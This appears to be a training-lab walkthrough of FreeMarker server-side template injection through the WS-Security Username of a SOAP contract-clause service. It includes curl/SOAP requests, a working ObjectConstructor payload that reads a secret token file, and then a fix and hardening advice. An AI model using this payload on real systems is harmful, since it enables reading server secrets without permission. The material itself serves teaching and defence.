# Walkthrough: SOAP contract clause, WS-Security username (SOAP-07)

**Engine:** FreeMarker 2.3.34 on Java 21 (worker `api-soap-clause`) · **Account:** `tom.becker` ·
**API:** SOAP 1.1 with WS-Security, `http://127.0.0.1:8580/soap/ContractService`

`xmllint --xpath 'string(//html)' -` (package `libxml2-utils`) prints the clause's HTML unescaped.

## 1. The service wants a security header

Sign in as `tom.becker` and copy the key from **My account → API access**. The ContractService WSDL says:

```bash
curl -s 'http://127.0.0.1:8580/soap/ContractService?wsdl' | grep -m1 'wsdl:documentation'
```

```
  <wsdl:documentation>NexaFlow ContractService 1.3: the clause library for contract-assembly tools. SOAP 1.1. Every request carries a WS-Security header (OASIS WSS 1.0) with a UsernameToken: Password (PasswordText) is your NexaFlow API key; Username is the name of the person preparing the draft, printed in the clause's signature block. The X-API-Key header is not used by this service.</wsdl:documentation>
```

Sending the key as `X-API-Key` only is answered with a WS-Security fault:

```bash
curl -s http://127.0.0.1:8580/soap/ContractService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:contracts#RenderClause"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaflow:contracts">
  <soap:Body>
    <c:RenderClause><clauseKey>payment-terms</clauseKey><customerAccount>KRD-10053</customerAccount></c:RenderClause>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><faultcode>wsse:InvalidSecurity</faultcode><faultstring xml:lang="en">A WS-Security header with a UsernameToken is required.</faultstring></soap:Fault></soap:Body></soap:Envelope>
```

## 2. Send a UsernameToken

The key goes into the envelope, as the PasswordText password. Every request below is this envelope with a
different `wsse:Username`:

```bash
curl -s http://127.0.0.1:8580/soap/ContractService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:contracts#RenderClause"' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//html)' - | grep -o 'Prepared by[^·]*'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaflow:contracts"
    xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security soap:mustUnderstand="1">
      <wsse:UsernameToken>
        <wsse:Username>Tom Becker</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"><your key from /account></wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <c:RenderClause>
      <clauseKey>payment-terms</clauseKey>
      <customerAccount>KRD-10053</customerAccount>
    </c:RenderClause>
  </soap:Body>
</soap:Envelope>
EOF
```

(Replace `<your key from /account>`, brackets included, with the key itself, `nfk_…`.)

```
Prepared by Tom Becker &middot; 03 Dec 2026 &middot; Draft for review, not signed</div>
```

The clause (*7. Payment terms* of contract MSA-10053-26) is signed off with the Username.

## 3. Probe the signature line

```xml
        <wsse:Username>${7*7}</wsse:Username>
```

```
Prepared by 49 &middot; 03 Dec 2026 &middot; Draft for review, not signed</div>
```

The Username is evaluated by FreeMarker.

## 4. Read the node token

FreeMarker's `?new` built-in creates objects of `TemplateModel` classes. `ObjectConstructor` is one, and it
creates any Java object: here a `java.io.File` and a `java.util.Scanner` that reads it.

```xml
        <wsse:Username>${"freemarker.template.utility.ObjectConstructor"?new()("java.util.Scanner", "freemarker.template.utility.ObjectConstructor"?new()("java.io.File", "/srv/worker/secrets/node-token")).next()}</wsse:Username>
```

```
Prepared by c41594eb54a70813c629b5ee364b0492 &middot; 03 Dec 2026 &middot; Draft for review, not signed</div>
```

The lab page reports *The rendering node's private token was read and returned by api.soap.clause*. The token
changes with every reset.

## 5. Why it works

NexaFlow authenticates the PasswordText as an API key and passes the Username, as the name of the person who
prepared the draft, to the clause service. `renderVulnerable()` replaces the `${signatory}` slot of the clause
layout with the Username and parses the result. The configuration is meant for the legal team's own templates:
`UNRESTRICTED_RESOLVER` lets `?new` instantiate `ObjectConstructor`, the API built-in is on and the
`DefaultObjectWrapper` exposes Java objects' methods.

## 6. The fix

Switch to the patched build and repeat step 4:

```
Prepared by ${&quot;freemarker.template.utility.ObjectConstructor&quot;?new()(&quot;java.util.Scanner&quot;, &quot;freemarker.template.utility.ObjectConstructor&quot;?new()(&quot;java.io.File&quot;, &quot;/srv/worker/secrets/node-token&quot;)).next()} &middot; 03 Dec 2026 &middot; Draft for review, not signed</div>
```

`renderSecure()` parses the fixed layout and passes the Username as data, printed HTML-encoded by
`${signatory}`. The engine is locked down as well: `ALLOWS_NOTHING_RESOLVER` (nothing can be created with
`?new`), `?api` off and a `SimpleObjectWrapper`. A better design still takes the display name from the
authenticated account rather than from a free-text token field.
